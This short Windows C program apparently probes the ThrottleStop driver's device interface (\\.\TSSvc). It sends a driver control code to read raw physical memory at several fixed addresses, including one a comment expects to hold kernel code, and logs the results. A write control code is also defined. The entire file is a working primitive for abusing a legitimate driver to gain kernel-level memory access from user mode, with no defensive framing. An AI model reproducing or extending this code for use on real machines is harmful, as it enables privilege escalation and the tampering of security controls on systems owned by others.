#include <windows.h>
#include <stdio.h>
#pragma comment(lib, "advapi32.lib")
#define TS_READ  0x80006498u
#define TS_WRITE 0x8000649Cu
int main() {
    freopen("C:\\Users\\om466\\ts_read_test.log","w",stdout);
    setvbuf(stdout,NULL,_IONBF,0);
    // Device name = \\.\<ServiceName> for ThrottleStop
    HANDLE h = CreateFileA("\\\\.\\TSSvc", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    printf("Device \\\\.\\\\.TSSvc open: %s (err=%lu)\n", h!=INVALID_HANDLE_VALUE?"OK":"FAIL", GetLastError());
    if (h == INVALID_HANDLE_VALUE) return 1;
    // Read physical memory at known addresses
    ULONG64 addrs[] = {0x1000, 0x10000, 0x100000, 0xFFFE0000ULL};
    for (int i = 0; i < 4; i++) {
        ULONG64 addr = addrs[i];
        ULONG val = 0;
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, TS_READ, &addr, sizeof(addr), &val, sizeof(val), &ret, NULL);
        printf("phys 0x%llX => 0x%08X ok=%d ret=%lu err=%lu\n", addr, val, ok, ret, ok?0:GetLastError());
    }
    // Test: read 8 bytes at 0x100000 (should be kernel code or data)
    ULONG64 addr8 = 0x100000;
    ULONG64 val8 = 0;
    DWORD ret8 = 0;
    DeviceIoControl(h, TS_READ, &addr8, sizeof(addr8), &val8, sizeof(val8), &ret8, NULL);
    printf("phys 0x100000 (8b) => 0x%016llX\n", val8);
    CloseHandle(h);
    return 0;
}
